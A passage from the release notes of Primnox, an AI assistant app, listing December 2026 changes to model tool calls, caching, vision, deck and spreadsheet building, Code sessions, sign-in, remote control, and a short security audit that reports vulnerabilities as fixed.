  A model with no tool support is asked again without them. `tools.native_calls` switches it.
- **Several calls in one reply.** The prompt said "One tool call per reply" and only the first ran; the
  rest were dropped without a word. Calls that only read (files, lists, searches) now run together, up to
  `tools.calls_per_reply` (8); one that changes something runs alone and the model is told what didn't run.
- **Caching for every provider.** Only the direct Anthropic route asked for it. Through OpenRouter, Claude,
  Gemini and Qwen now get `cache_control` on the fixed preamble and the end of the conversation, and every
  conversation sends a `session_id` (a hash) so OpenRouter keeps it with one provider and its cache.
- **Cache counted.** `prompt_tokens_details.cached_tokens`, `cache_write_tokens` and DeepSeek's
  `prompt_cache_hit_tokens` are read; Usage showed 0 cache reads for DeepSeek, where caching happens on
  every step.
- **Pictures to models that can see.** A picture reached the model only as OCR text. Claude, GPT, Gemini,
  Grok, Qwen-VL, Pixtral and the like now get it (resized to 1568 px, four a message); others get the text.
  With the Privacy Mirror on, pictures stay on the PC: a picture can't be scrubbed.
- **Which models see, from OpenRouter itself.** A real test on 2026-12-21 sent DeepSeek V4.1 Flash a picture
  of "ERROR 418 TEAPOT" and got "Hello, World!": Primnox's table said DeepSeek can't see, OpenRouter's model
  list says it can, so the picture was dropped. Primnox now reads that list (public, once a day, in the
  background) for which models take pictures and which take tools, and falls back to its table without it.
  Checked against real models the same night: DeepSeek made two reads in one reply natively, read 2,048
  tokens from cache on a repeat (about 6x cheaper), Claude through OpenRouter wrote then read its cache
  (about 11x cheaper), and GPT, Gemini and DeepSeek all read the picture.
- **Helpers' cost.** Code helper agents threw their usage away; each one's tokens and cost are now counted
  into the turn and shown in its summary.
- **Code:** `!npm test` runs a command as typed with its output kept in the session; a status line of your
  own from `statusLine` in `code_settings.json` (never a project's); "think hard" and "ultrathink" raise the
  effort for one request.

### Decks look like Primnox, and fit (2026-12-20)

A deck from DeepSeek Flash was 13 slides of text boxes in Cambria and Calibri: the PowerPoint skill was
written for a model that can see its slides, and here nothing renders. Decks are now built with a deck kit
(`skills/pptx/scripts/kit.js`): the model writes what each slide says and picks one of 13 slide types
(cover, statement, stats, section, points, cards, steps, timeline, compare, chart, table, quote, closing),
and the kit lays it out, sizes the type to fit, and says which words are too long. The default look is
Primnox's own Desk: black slides, solid teal, periwinkle, bone, amber and clay tiles, big bold type. A look the
user describes becomes its own theme, and Paper, Boardroom, Midnight and Mono are there for something plain.

The skill now opens with the steps in order: who the deck is for, an outline of one point per slide with
titles that say the point, a slide type for each, build, check what the kit and the review report, and a
short reply. A follow-up that asks for a change ("make it warmer", "change slide 3", "rebuild it") keeps the
skill the turn before used; it used to arrive with none, and the model edited the deck blind.

"Deck" means PowerPoint: "make me a pitch deck", "a deck about our Q3 numbers", "keynote slides" now build a
.pptx. An HTML or animated deck is still there when asked for in those words ("an html deck", "animated
slides").

### PDFs, charts and video work on a plain Python (2026-12-20)

The installed app runs code with the computer's own Python, and a python.org install has none of the
libraries documents, charts, data and video are made with: on the packaged alpha.3 all 13 were missing.
The model wasn't told, so it wrote `from PIL import ImageFont` and failed. Now it is told which are missing
and what to use instead, and **Settings › General › Python libraries** installs them once, about 330 MB,
into `%LOCALAPPDATA%\Primnox2\pylibs`, never into the user's Python. The sandbox reads that folder
read-only. The install page now says Primnox needs Python for this.

### A long attached deck is read whole, in minutes less (2026-12-20)

"Explain each topic" on an 84-slide lecture deck ran 10 minutes and 30 tool steps, then answered from part
of it. `read_asset` gave the first 2,000 characters and no way on, so the model wrote a python-pptx script
for every few slides and needed a `read_result` after each. Now a document comes a page at a time (up to
24,000 characters) with where to go on, and `find` jumps to a word. An uploaded deck is also read like
`read_file` reads one: grouped shapes, charts, picture alt text and speaker notes, which that deck kept
its topics in (60,773 characters before, 75,531 now).

Stopping that turn kept a reply of 31 blank lines, shown as a blank reply "incomplete". A reply of line
breaks alone now reads as "Stopped before replying", with Try again.

### A workspace edit finds its file (2026-12-20)

Fixing a deck, the model named the file in its edits as `"file": "deck.js"`, then not at all, and each edit
was refused as "no file ''" until it guessed `path`. Other names for the key (`file`, `filename`, `name`) now
work, and an edit with no file goes to the one file that holds its old text. When it can't tell, it says
which key to add and lists the files.

### What you type while Code works is no longer lost (2026-12-20)

A message typed while a request ran is read after the current step. In Code, one that arrived too late
was marked missed and dropped: "the project is PRIMNOX" and its path, typed during a minutes-long scan of
the user folder, were gone once the request was stopped. Now a request that ends by itself sends them on as
the next message, as chat already did, and one that is stopped puts them back in the box. Opening a chat or
session no longer sends an old missed message again.

### A Code reply that only says what it will do goes on to do it (2026-12-20)

DeepSeek Flash answered a Code request with "I'll map the project first, then dig into what it actually
does." and no tool call, and the turn ended there. "First", "start by" and "begin with" are now caught like
"next I'll": the model is told once to do it.

### The docs catch up (2026-12-20)

Slides says what a deck request gets now (PowerPoint in Primnox's look, other looks by asking, an HTML deck
by name); Sheets has asking for a CSV; Code has Esc from anywhere and Primnox asking to add an outside folder;
Artifacts says what Primnox checks before you see it. The skills table, the settings list (signed-in
devices) and the version on every page (it still said alpha.1) are rebuilt from the code, and the in-app
help knows about decks, CSVs, Esc and outside folders.

### A deck script can load the rest of its workspace (2026-12-20)

Running one file of a workspace sent only that file to the sandbox, so `run.js` doing
`require('./deck.js')` (or a Python file importing its neighbour) failed with "Cannot find module".
Building a deck failed this way twice in a row. The workspace's other files now go along, beside it.
Also, a long `files` or `edits` value sent with a stray closing bracket at the end is no longer refused
whole.

### SVGs are checked before the reply (2026-12-20)

An SVG with a colour that isn't one (`stop-color="#553venue"`), a gradient or filter that doesn't exist, or
markup that won't open is now sent back to the model to fix in the same turn, instead of shipped with "say
the word and I'll fix it". A change to an artifact is told only what that change broke.

### Security updates for Primnox Web's server (2026-12-20)

Fastify 5.12.10 and its `fast-uri` and `semver` fix two high and one moderate published vulnerabilities,
among them a crash on a malformed request. DOMPurify, used through Mermaid, moves to 3.5.2.

### Models load in the installed app again (2026-12-20)

In 2.0.0-alpha.3 the packaged engine left out a data file the `kernels` library reads as it is
imported, so every model failed to load: every tool was offered on every turn, memory search matched
words only, and the Privacy Mirror ran on its patterns alone. The file ships now, and the build stops if
it is ever left out again.

### Ask for a CSV or Excel file and get a spreadsheet (2026-12-20)

"Generate an excel csv for a house pricing dataset" got a web page that generated the rows, editable only
after a second request. A request for a CSV, an Excel file or a table of data now gets a spreadsheet beside
the chat, with the rows in it, to edit there and download as .xlsx or .csv.

### A reply cut off by closing Primnox says so in words (2026-12-20)

After a restart, a reply that was being written showed "interrupted by shutdown". It now says "This reply
was interrupted when Primnox closed. Retry to carry on.", the same words it shows at the moment it happens.

### Code asks for a folder instead of giving up (2026-12-20)

When you ask about files outside a Code session's folder, Primnox now asks "Let Primnox read and change
files in this folder too" and carries on once you agree, as Claude Code does. Before, it could only tell
you to add the folder yourself and ask again. It asks every time, whatever the mode, and it can never be
given Primnox's own data folder (your chats, account and keys).

### Esc stops a reply from anywhere in Code (2026-12-20)

Esc stopped the running reply only while the cursor was in the message box; after a click on a step or
the transcript it did nothing. It now stops it from anywhere in the session, except in a text field or an
open dialog or menu, where Esc already means something. Background commands (a dev server) still stop with
their own Stop button.

### Links open in your browser, and Docs no longer takes over the window (2026-12-20)

On the desktop, links meant for a new window (Admin's Docs, web pages in the side panel) did nothing, and
Docs then loaded in the app's own window, with no title bar or way back but Alt+F4. They now open in your
default browser. Only web and mail addresses leave the app.

### Primnox Web signs in like the desktop app (2026-12-20)

Primnox Web's sign-in is now the desktop's: the drop and "Who are you?" on one side, email and password
together on the other, with Create an account and Forgot your password? below. It used to ask for the
email and the password on two separate cards. The desktop's Continue with GitHub isn't on the web yet,
because GitHub sign-in isn't set up for the account service.

### The app no longer fights a dev backend for its port (2026-12-20)

The installed app used to kill whatever Python program held port 4109 when it opened, so a dev
backend (Primnox Code working on Primnox's own source, say) died the moment Primnox started. Now
the shell starts its backend on 4109 when that's free and on a free port when it isn't, and tells
the window which before the page loads. Only a leftover backend of its own is still cleared away.
On the other port, signing in through a browser (GitHub, Google) doesn't come back, because those
services only know 4109; email sign-in works either way.

## 2.0.0-alpha.3 — 2026-12-20

The first update that reaches copies by itself since the new key: 2.0.0-alpha.2 offers it as **Update ready**.

### Signed-in devices (2026-12-20)

**Settings › Account › Signed-in devices**, for everyone, on the desktop and on the web: every phone, browser and
computer signed in to the account, when each was last used, **Sign out** for any of them, and **Sign out everywhere
else**. A device signed out there is refused by Primnox's server and the relay within a minute (the server now asks
whether a token's session still exists, cached for a minute), and a desktop whose session was ended elsewhere shows
itself as signed out instead of staying "signed in" with a dead session. The desktop names itself to the account
("Primnox on Cyanexani").

## 2.0.0-alpha.2 — 2026-12-19

Signed with a new updater key (the old one was lost), so a copy of 2.0.0-alpha.1 can't update itself to this one:
install it by hand, once. Everyone signs in again, now to the same account as Primnox Web.

### Admin on the desktop too (2026-12-19)

Admins and managers now see **Admin** in the desktop app, and in a browser using a PC through remote control. The
desktop's backend asks Primnox's server for the dashboard as whoever is signed in (`/web/admin/*`,
`account/admin_proxy.py`); the server checks the role on every call, as before. Opening a tester's chats, invites
with their sign-in email, and the Docs button work there too.

### One account for the desktop and Primnox Web (2026-12-19)

The desktop signed in to a Supabase project of its own, so the same person was two different users, and remote
control's relay, which checks Primnox Web's sign-ins, turned every PC away as "sign-in expired". The desktop now
signs in to Primnox Web's project: the same email and password work in both. That project only offers email sign-in
for now; GitHub sign-in comes back once it is switched on there. Someone already signed in on the desktop signs in
once more.

### Project P's guesses are checked on the server (2026-12-19)

The page carried the answer as a fast hash, the whole scorer as WebAssembly, and a global function to call it: a
brute force found the word in seconds, and the scorer answered the right word differently from all others. Now the
Web server checks and scores each guess (`POST /p/guess`, thirty a minute from one address), and the page holds
neither the word nor the rules (230 KB down to 97 KB). The word lives only in Render's settings, and the scorer is committed sealed (AES-256-GCM) with its key there too.

### primnox.tech, polished (2026-12-19)

The tab icon no longer vanishes on a light tab bar (its stem was near-white); there is now a `favicon.ico`, a
home-screen icon, a web manifest, a sitemap, `robots.txt`, and structured data saying what Primnox is and that it is
free in testing. On a phone, the head tile of each page is only as tall as its words, and the three "Ask for a file"
cards sit side by side to swipe instead of filling three screens. Hover effects are for a mouse only, so a tap
doesn't leave a card tilted. The first film's still is fetched first, and the other films' stills wait until their
film is next: the front page's first load fell from 725 KB to 572 KB. An old link to /docs/ now says where the docs
went. Checked: text contrast passes in light and dark, one h1 a page with no skipped levels, every image described,
focus visible from the keyboard.

### The docs are for admins and managers (2026-12-19)

The docs left primnox.tech. The Web server serves them at `/docs/`, and only to someone whose role is admin or
manager: **Admin › Docs** in Primnox Web asks the server for a ticket that works once within a minute, the new tab
trades it for a cookie good for eight hours, and every page checks the role again (cached for a minute, so taking a
role away shuts the docs within the minute). `node documentation/build.mjs` now also copies the built site into
`web/server/docs-site/`, which goes out with the server. The public site lost its Docs links.

### Primnox Web checked against ten common attacks on web apps (2026-12-19)

Mass sign-ups, finding who has an account, reading the database or a storage bucket with the public key, making
yourself admin, unlocking paid features from the browser, reusing a reset link, a 2 GB upload, published source
maps, and old keys. Two were open, both fixed:

- **Another person's backup could be written to.** A signed-in person could edit their own `github_connection` row
  through Supabase's public API and point it at someone else's GitHub installation (the ids count up); the sync
  job would then commit into that person's backup repository, over its key files. Owners now only read their rows
  (migration `0011`); the server, which writes them, isn't held by these rules. `devices` and `beta_key_escrow`
  stay writable: the desktop app writes them as the signed-in person.
- **No rate limit.** `RATE_LIMIT_PER_MIN` was read by nothing. It now limits each signed-in account (600 a minute by
  default), answering 429 with a sentence and `Retry-After` (`web/server/src/rate-limit.ts`).

Sound already: sign-in says the same for a wrong email or password; beta credit and admin go only to emails on the
server-side roles list, with a capped key and replacements disabling the old one; attachments are private per
person and capped at 25 MB, the public bucket can't be written; no source maps are published; no real key is in
the repository's history. Two depend on Supabase settings outside the repository: **Confirm email** must stay on
(otherwise anyone can register an invited email, an admin's included, and take its role) and sign-up rate limits
or a CAPTCHA keep mass sign-ups out.

### Use your PC from Primnox Web (2026-12-19)

Turn on **Settings › Account › Remote control** on a PC, and Primnox Web lists it under **Settings › Account › Your
PCs** in any browser signed in to the same account. **Use this PC** turns the tab into that PC's own Primnox: its
chats, Code sessions, terminal and models, everything running on the PC. A bar across the top says which PC it is,
goes red while the PC is unreachable, and has the way back to Primnox Web. There is nothing to pair: the account says
who, the PC's switch says whether.

The PC keeps one connection to the Web server's new relay (`web/server/src/relay.ts`), which joins a browser to a PC
only on the same account. Each link makes its own keys (P-256, then AES-256-GCM with counters), so the relay carries
only sealed frames. Permissions still ask, in the browser. The account, its backup, encryption, exporting model keys
and remote control's own switch stay on the PC (`remote/policy.py`, checked by the connector and again by the
server). Design: `docs/remote-control.md`.

From a browser using a PC, Settings leaves out what the PC would refuse (signing out, GitHub, backup, encryption, key
export, installing or signing in to coding tools, connecting Google) and says to change it on the PC. A Code terminal
whose connection drops, here or on the desktop after a backend restart, connects again by itself, without typing the
terminal's own replies to old queries into the shell as its history comes back.
### Code's start screen: one question, and what the session needs under it (2026-12-19)

"What's next, <name>?" over one box. Under it, left to right: the folder (search, recent folders, Start from
scratch, which makes a new git repository under ~/Primnox projects, Open a folder), where it runs (this PC, which
branch, a worktree or not), then the model and how hard it thinks (Auto, Low, Medium, High). A worktree starts
from the chosen branch; without one the folder switches to it, and says what to do if that would lose work. The
project cards under the box are gone: recent folders are in the folder menu.

### A chat's summary is written by that chat's own model (2026-12-19)

The same holds now for everything else asked on a chat's behalf: its title and tile, a Code session's goal check,
prompt hooks, and commit and pull-request messages (which carry the diff). Each went to the active model; a chat kept
on a local model had them sent to the cloud. And a compacted tool history keeps its links to the full results: they
were the first thing cut when the summary ran long.

When a long chat nears its context limit, its older turns are summarised. The active model wrote every summary,
whatever the chat ran on: a chat on a local model had its older turns sent to the cloud when a cloud model was active,
breaking "local never falls back to cloud", and a chat on a large window could overflow a small active model and get
no summary. The chat's own model writes it now, by the route its replies take (`oneshot.complete_json_for`).

### 102 bugs fixed (2026-12-18, 2026-12-19)

The ones you will notice:

- **The context window follows the model.** A reply on another model is sized for that model's window, and Code's
  context meter changes when you switch models.
- **Usage limits are shown.** The usage panel has Antigravity's weekly and five-hour limits, with when each refills, and
  today's spend on paid models.
- **No more freezes from slow reads.** Twenty routes (the first health check, search, memory rechecks, the knowledge
  graph…) held every other request while they ran; they run on worker threads.
- **Failures say so.** Deleting, pinning, moving or archiving a chat, saving an edited file, and deleting in Study failed
  in silence; a course or lesson even left the screen and came back. Each now says what failed and why.
- **Typing in Japanese, Chinese or Korean.** The Enter that confirms a word no longer sends, saves or opens anything
  in eighteen boxes that acted on it (search, memories, calendar events, sheet cells, renames…).
- **Switching sessions or courses mid-load** no longer shows the one you left: its late answer is dropped.
- **Secrets go when you remove them.** A keychain that refused to delete a key, a token or the vault's words was
  taken as success; it is reported now.
- **Code worktrees** work for a name used before and say what to do in a repository with no commits.

### Antigravity answers in 2-4 seconds, not 8-13 (2026-12-18)

- agy spent 6-7 s starting up before it read a word of the prompt, and Primnox started a new one for every
  reply and every tool step. The bridge now keeps one started and waiting: measured on a one-word reply,
  first text 7.4-9.1 s before, 1.5-4.0 s after, back to back or not.
- The first reply after Primnox starts is warm too: Primnox asks the bridge to start one at launch when
  Antigravity is the model in use. After two hours unused nothing is kept waiting.
- A bridge left running older code (it outlives Primnox) is replaced when Primnox starts, so changes to it
  arrive without restarting the PC.

### Code looks like the rest of Primnox (2026-12-18)

A sweep through Code fixed 106 issues. The ones you will notice:

- **A session opens on its desk colour**, with its name as the cover when the first request is a long brief, and
  that brief formatted and folded instead of raw markdown.
- **A calmer transcript.** A request's thoughts are one Thinking row; look-around steps fold into one "Explored" row;
  a one-off "Allowed once" folds into the command it let run; diffs open while a request runs and stay small after.
  Written files count their lines, hunks read "Lines 56–62", and tool-result wording a model copied into its reply
  is not shown.
- **Artifacts** are one button away in the session bar. Deleting or renaming one elsewhere updates Code.
- **Archived sessions come back** from Archived at the end of the session list (they had no way back), and the
  Changes pane can start a git repository when the folder has none.
- **On a phone** the session bar fits, with its tools in More; panes sit beside the session from 900px.
- **Failures say so.** Stop, Retry, pin, archive, delete, rules, races and background commands no longer fail
  silently, and raw exceptions became sentences. Rewind no longer opens on a greyed-out choice or loses focus.
- **Screen readers** hear which request a Rewind or Fork is for, each row's own button names, task states, and
  Find a file's highlighted file; Rewind, Fork and Undo are named by the words on them.

### One model instead of Jev (2026-12-18)

- **Jev is gone.** It read each message and picked a model for it; now the model you choose answers, and nothing in
  between decides. On Primnox Web the beta credit answers with **DeepSeek V4.1 Flash**
  (`deepseek/deepseek-v4.1-flash-1214`), and a beta key saved on Jev moves onto it by itself.
- With it go the free-model fallback on the web, "Jev · low" under replies, the admin dashboard's Jev section,
  **Stronger model for hard questions** in Settings, and clicking by sight in computer use (`click_seen`,
  `look_at_window`), which looked through Jev. A window with nothing to read is worked from a screenshot, as before.

### The model designs your tiles (2026-12-18)

- **A chat's tile on Home is designed by the model** that read it: a few words for what it is, in place of your first
  message cut short; the colour and drawing that suit it; and, when it comes down to one figure ("₹80,000", "Fri 10:00"),
  that figure, big. Asked in the same call that names the chat, so it costs nothing extra; older chats get theirs the
  first time they are on the desk. The chat opens in the tile's colour. Follows Settings › smart titles.

### Costs less, and says what it costs (2026-12-17)

- **A daily limit for paid models**, $0.25 until you change it (Settings › Models). At the limit Primnox stops and asks; one
  button goes on. It counts every request, also the ones nobody sees, like saving a memory.
- **The price of a reply is under it**, when the provider says what it charged.
- **A simple question sends about a third less.** Tools a chat shows no sign of needing are named instead of described, and
  explain themselves when called.
- **Jev no longer uses its expensive model** unless you turn that on.

### Fixed: memories left without names hidden (2026-12-17)

- Filing a saved memory with a cloud model now goes through the Privacy Mirror, as chat messages do. Names, numbers and
  addresses in it were sent as they were written.

### Works with more models (2026-12-17)

- Tool calls are understood in every form we know of, from Llama, Qwen, Mistral, Gemma, GLM, Kimi, DeepSeek, gpt-oss,
  Granite, Phi, Cohere, Nemotron, MiniMax, LFM, Seed, Inkling and Claude, and when a server sends them in a field of their own.
- **A new website** (`website/`), in the app's own look: pick a request and the real app answers it. It opens by turning
  Project P into Primnox, and Project P (`project-p/`) now leads there when the P is guessed. See both with
  `node scripts/build-site.mjs` and `node scripts/serve-site.mjs`. Live since 2026-12-18, with pages for pricing, download,
  what's new and privacy, and the docs. Project P is live on its own host, and a right guess drains its ink into the P like water
  down a drain before the site takes over. [The website](documentation/pages/website.md) says how all of it is published.
- **Privacy Mirror reads each message once.** It scanned the whole conversation again at every step, half a second more each
  time: a 35-step Code job took over four minutes and now takes 17 seconds, without the model's own time.
- **Long Code jobs keep going.** DeepSeek has no step limit, and other models 150 steps in a
  Code job, where a chat's 30 stopped them. Blank replies are counted in a row, not over the whole job; a model that plans for
  thousands of words without saving a file is told to act; and a reply that is still arriving is not cut at three minutes.
- **Auto mode in Code**: edits and commands run without asking. It still stops before deleting, publishing, downloading,
  showing a key, changing the computer or leaving the project folder, and says why. "Edit automatically" asked for every
  command, seven times in 45 seconds to list one folder.
- **Primnox Web has the daily limit** for your own keys, asks once more by itself after a blank reply, and passes over the
  OpenRouter companies that send them. Jev no longer uses GPT-6.1 Terra there: hard questions get more thinking instead.
- A file made in a chat before anything was said opens again with that chat, and is on the desk. The desk has no gap when
  it holds four things.
- Searching for words said in a long chat scrolls to them again.
- **Study:** a lesson cut short by the daily limit or a silent model says so, stops asking, and offers more for today in
  place. The arrow keys step through a lesson from the start, and the zoom buttons no longer hide behind the ask box.
- Cards: a plan gets the whole width, rows of cards fill it, and on a phone nothing is drawn over the buttons.
- A reply that gets lost on the way is asked for once more by itself, with the tools offered in the request itself.
- **OpenRouter companies that send blank replies are passed over**, for ten minutes after one and for a week after two.
- A model that goes round and round in its own thoughts is stopped instead of paid for, and a garbled tool call is asked
  for again instead of shown.
- Cards are read even when a model writes them a little wrong.

### Cards Primnox designs (2026-12-17)

- **A reply can be a card.** When an answer is something to glance at or act on, the model designs a card for it: the
  words, a big figure, rows, a checklist or bars, its colour, its drawing and its buttons. A button sends its words as
  your next message. Cards are data only: no HTML, links or scripts. Copying or reading aloud gives the same in words.

### Code: the rest of Claude Code's commands (2026-12-17)

- **`/batch`** splits one big change into 2 to 20 parts, each done in a session and a copy of the project of its own, with
  a board that shows them and merges each when you say. The parts are shown to you before anything starts.
- **`/add-dir`** lets a session work in another folder too. **`/output-style`** changes how Primnox answers in a project.
- **`/import`** brings instructions, commands, skills, agents, rules, hooks and servers from Claude Code, Codex, Gemini CLI
  and Cursor. Nothing is replaced, and what runs by itself is yours to tick.
- **`/doctor`** names what is wrong with the setup and offers the fix. **`/insights`** looks back on how Code was used.
- **`/fewer-permission-prompts`** stops asking about commands you always approve. **`/focus`** hides the steps.
- **Hooks** can also call a web address or ask the model, run alongside, and apply only `if` a rule matches.
- What Code asks you is a tile like the rest of the app, and sessions in a copy of a project are listed with the project.

### Skills you make by asking (2026-12-17)

- **Library › Skills.** Say what Primnox should be good at and the model writes the skill. Read it, change it, or ask for
  a change in your own words. Nothing is kept until you save it. Asking in a chat works too, and asks before keeping.
- Every skill is a tile with its whole text, something to try and a switch. One that is off is never read.
- **Seven everyday skills**: trips, CVs and cover letters, captions and posts, food, hard choices, learning anything and
  interview practice. They cost nothing until a message needs them.
- A skill you made works together with Primnox's own instead of replacing them.

### The desk: a new look (2026-12-17)

- **Primnox opens on your desk**: large coloured tiles of what you are working on (chats, files, Code sessions, notes
  and your next event) over one big box to ask in. Files show a picture of themselves. Press a tile and it grows into
  its chat. The chat you left is the first tile, so Primnox no longer opens inside it.
- **Your first question is the cover of its chat**, in the colour its tile has. Code sessions and projects have one too.
- Bold type throughout (DM Sans, kept in the app), larger replies, light main buttons on dark, pill tabs, and calendar
  events in solid colour.
- A sheet's picture shows its figures; it showed the code the sheet is kept as.
- **A drawing for every empty place** (files, artifacts, notes, projects, calendar, memory, lessons, the graph, a search
  with no results, no connection), on a whole tile of its colour with the one thing to do next.
- **File icons of Primnox's own**, one matching set, in place of the borrowed ones.
- Library's All shows what Primnox made as well as what you uploaded. It said "No files yet" over them.
- The window is black from its first frame, as the app is.

### Documentation (2026-12-17)

- 49 pages on using Primnox, Code, models, privacy, and how it works inside, with search. Every command, shortcut,
  setting, tool and route is listed from the code itself, so the lists can't go out of date.

### Code: goals, side questions, and more say over what runs (2026-12-17)

- **/goal all tests pass**: Primnox keeps working until that is true. After each reply it checks what the tools really
  returned, and goes on if something is missing. It stops when the goal is met, when you stop it, or after 20 rounds.
- **/btw** asks something on the side and **/recap** says where a session is. Neither is added to the conversation.
- **/context** shows what fills the model's window, part by part.
- New commands: /security-review, /simplify, /run, /rewind, /model, /effort, /rename, /copy, /export. /diff and /clear
  find /changes and /new.
- **Ask rules** (`"ask": ["Bash(git push:*)"]`) always ask, whatever else allows it.
- Hooks for seven more moments: before a message is read, when a tool fails, when a helper starts or ends, when Primnox
  waits for you, when a reply fails, and when a session closes.

### The panel beside a chat is a place to work (2026-12-17)

- **Tabs** for the files you have open, kept for each chat, and **+** to open another or start a new one.
- **Documents are typed on where they stand**: headings, lists, checklists, tables, links, quotes, code, pictures and
  diagrams, from the bar at the foot, "/" or Markdown as you type. They save themselves; one sitting is one version.
  A block nobody touched keeps its Markdown exactly as it was written.
- **Sheets**: a grid with formulas (across sheets too), number formats, colours, borders, checkboxes, dropdowns, charts,
  sorting and frozen rows. Saves as Excel or CSV. The model can make and change one.
- **Whiteboard**: notes, shapes, sections, arrows that follow what they join, pen, highlighter, stamps, pictures, five
  ready-made boards, pages and a timer. Saves as PNG or SVG.
- **Slides**: ready-made layouts, six themes, speaker notes, presenting. Saves as PowerPoint with real text and shapes.
- **Design**: artboards (Desktop, Phone, Square, Letter), layers, lining up, presenting, each artboard as a picture.
- **Data**: paste rows or choose a file, pick a dashboard, an analysis, a scrolling story or a short, and Primnox builds it.
- **New file** beside the message box starts one before anything has been said.
- **Comments** on words, a cell, a note or the whole file: reply, resolve, or ask Primnox to do what one says.
- **Suggesting** in documents: what you type is put forward, and each change is accepted or rejected on its own.
- **Open Excel or CSV** as a sheet. **Ask Primnox** is about the cells or things you have chosen.
- A chat with only files in it is named after the first one, and opens on them.
- The model can make and change all of these, and is told which files are open and which you changed by hand.
- Editing, Viewing or As text; Share holds copy, download and print; **Ask Primnox** sits in the same bar.
- If the chat changes a document while you type in it, you choose which to keep.
- Fixed: opening a diagram from its card crashed the page in Safari.

### Change Word, Excel, PowerPoint and CSV files by hand (2026-12-17)

- **Edit** in the file viewer, on desktop, web and phone. Type into a document or a slide; bold, italic, underline;
  Enter for a new line or bullet; move or delete slides. Type into cells, and the totals follow.
- **Each save is a version.** The one before is in Versions. Closing the viewer keeps what was typed.
- The rest of the file comes through as it was: only the parts that were touched are written again
  (`frontend/src/web/office/edit.ts`). A formula Primnox can't work out is left for Excel, and it says so.
- Asked to change a document in the chat, Primnox opens it and changes it instead of writing it again, starting from
  your edited copy.
- A file's card in an old message opens its newest version.

### Primnox's own screens, by the same rules (2026-12-17)

- **Menus grow out of their button** instead of their own middle, and tooltips do too. The next tooltip along a row is
  there at once.
- **Quicker where you wait:** lists arrive in half a second (it took nearly one), dialogs close in about half the time.
- **Shortcuts don't wait for motion.** Ctrl+K and moving between screens by key go straight there.
- **Rows, cards and tiles press in** under the pointer, not only buttons.
- **Settings are one list** with lines between, not a box round every switch. Large headings sit tighter.
- Tabs that run off the side of Library fade where there are more. Code says the day for anything over a week old.

### Pages that feel better, and Apple's style when asked (2026-12-17)

- **ui-feel**, a new skill that comes with every page and app: what should move, how fast, buttons that answer a press,
  menus that grow from their button, drags that follow the finger. From Emil Kowalski's skills (MIT).
- **apple-style**, a new skill for "make it look like an iPhone app". From dickwu/apple-design-skill (MIT), without
  Apple's own guideline text, which that licence doesn't cover.

### Jev decides in the desktop app, and sees for computer use (2026-12-17)

- **Pick Jev and it reads each message once,** then one model does the whole job: Claude Haiku 5.5 for easy
  messages and quick jobs on your computer, GPT-6.1 Terra for hard ones. Jev Router could change model halfway.
- **Primnox can click what only a picture shows** (games, players, drawn apps): Jev is shown the window and says where.
  It asks before the first picture of a window is sent, and doesn't click when it isn't sure.
- **Looking to check:** "is the video playing?" is answered from a picture of the window.
- Primnox uses the newest Jev by itself (1.14 today). Older ones can be chosen, but 1.13 can't say where something is.

### A long job no longer dies when the model goes quiet (2026-12-17)

- **Fixed:** when a model went silent after some tools had run, the whole job failed. It is now asked to go on from where
  it stopped, up to twice. If it still says nothing, the message says how many steps were done.

### Change part of an artifact, compare versions, and pages that fix themselves (2026-12-17)

- **Point and change:** choose any part of a page and change its words, size, colours or place yourself, at once and
  with no model. Copy it, remove it, undo, and save it all as one new version. Or say what should change there, as before.
- **Compare two versions** side by side or with a line to slide between them, scrolling together. Keep the one you like.
- **A page that breaks as it opens is sent back once,** after five seconds in which you can say no. A blank page counts
  as broken. Turn it off in Settings, General, Fix broken pages.
- **Small changes are small on the web:** the model sends only what changes instead of the whole page again. If that
  doesn't fit the page, it is asked once for the whole thing.
- **Fixed:** the line number of a page's error counted Primnox's own lines, so a fix was sent looking in the wrong place.

### Every file opens on the web, and opens better everywhere (2026-12-17)

- **Primnox Web reads Word, Excel and PowerPoint files.** Attach one and the model gets its words, tables, numbers and
  speaker notes; open one and it looks as it does on the desktop. The file is read inside the page, so it still never
  leaves it unsealed. CSVs open as sheets, Markdown as a document and web pages as pages; all were plain text.
- **PDFs are drawn by Primnox itself,** in one look with the rest: zoom, find, links and passwords. They show on phones
  now, where the browser showed one page or nothing.
- **Decks made in PowerPoint look right:** shapes keep their colours, arrows and drawings their outlines, with picture
  backgrounds, dark templates, styled tables and a line over bars. On a phone a swipe turns the slide.
- **Sheets:** choose a range to see its sum, average and count, and copy it. Find steps from match to match. 2,000 rows
  open instead of 500, and only those in view are drawn.
- **Word:** lists are numbered as Word numbers them, text inside content controls is no longer missing, and there is
  find and a text size.
- **On a phone a file fills the screen.** Download and Close are small buttons by its name.
- **Fixed:** the keys stopped working at the last slide, and after using a link in a PDF. In Safari, words typed while a
  file was attaching could vanish.

### Skills with taste, better files, and viewers that show them (2026-12-16)

- **New skills:** designing a screen (nine worked-out looks, rules with numbers, what makes a page look generated,
  and a checklist), building a backend, spreadsheets and diagrams. The app-building skill makes artifacts now,
  not stored files that never run. **Primnox Web has the design, backend and diagram ones too**: it had none.
- **Primnox checks finished work itself** (desktop). A page, deck, workbook or Word file is looked over as it is made,
  and what is wrong (things that can't work here, text too faint or cut off, missing labels, numbers stored as
  text) goes back to the model to fix before it answers.
- **Excel files are designed:** formats, frozen headers, real totals, native charts and a summary sheet, with every
  formula showing its answer in any viewer. Word files use real styles, with tables and page numbers. Tables in
  a PDF no longer run off the page.
- **The file viewers are new.** Slides look like slides, with charts, tables, thumbnails, notes and Present. Excel has
  its formats, formulas, frozen headers, charts and search. Word reads in order on its page. A saved web page
  opens as a page. Before, slides were a list of their words.
- **Polish the design** is in a page's quick edits.
- Wrapped points on a slide line up, and slide tables keep their type in PowerPoint.

### Pinned artifacts and a version timeline (2026-12-16)

- **Pin an artifact** and it stays in the sidebar under "Your artifacts". Pressing it opens it on its own, filling
  the window like an app. Asking for a change there opens the chat it came from.
- **Timeline:** every version of an artifact as a picture, with what changed and when. Step along it with the arrow
  keys, and restore any of them.

### Artifacts you can work on yourself (2026-12-16)

- **A bar at the foot of every artifact** holds its tools and a box to ask for a change, so you can ask from
  full screen or a phone without going back to the chat. It says when Primnox is working on it.
- **Tweaks:** change a page's colours, corners, typeface and size and see it at once. The page keeps running
  while you do. Saved as a new version, so it can be undone.
- **Edit any artifact by hand,** not only documents: web pages, images, diagrams and code, with the result
  beside the text as you type.
- **See a page at phone or tablet size.**
- **Pictures and diagrams** zoom and drag, with the wheel, a pinch or the keys. Pictures download as PNG.
